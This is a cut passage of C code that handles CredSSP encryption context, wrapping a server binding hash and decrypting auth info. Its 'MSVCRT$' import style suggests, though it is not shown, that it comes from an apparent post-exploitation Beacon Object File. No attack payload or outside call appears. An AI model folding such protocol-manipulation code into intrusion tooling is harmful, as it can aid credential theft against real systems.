    MSVCRT$memcpy(savedKey, g_credssp_key, g_credssp_keylen);

    DgCredsspSetContext(etype, key, keyLen);

    DG_BUFFER plain = {0};
    DgBufInitFrom(&plain, serverBindingHash, 32);

    BOOL ok = DgCredsspWrap(&plain, cipherOut);

    DgBufFree(&plain);

    //restore context
    g_credssp_etype = savedEtype;
    g_credssp_keylen = savedKeyLen;
    MSVCRT$memcpy(g_credssp_key, savedKey, savedKeyLen);

    g_credssp_seq++;  //increment seq

    return ok;
}


//credssp decrypt authinfo

BOOL DgCredsspDecryptAuthInfo(
    int etype,
    const uint8_t* key, uint32_t keyLen,
    const uint8_t* cipher, uint32_t cipherLen,
    DG_BUFFER* plainOut)
{
    //same as pubkeyauth decrypt
    return DgCredsspDecryptPubKeyAuth(etype, key, keyLen, cipher, cipherLen, plainOut);
}
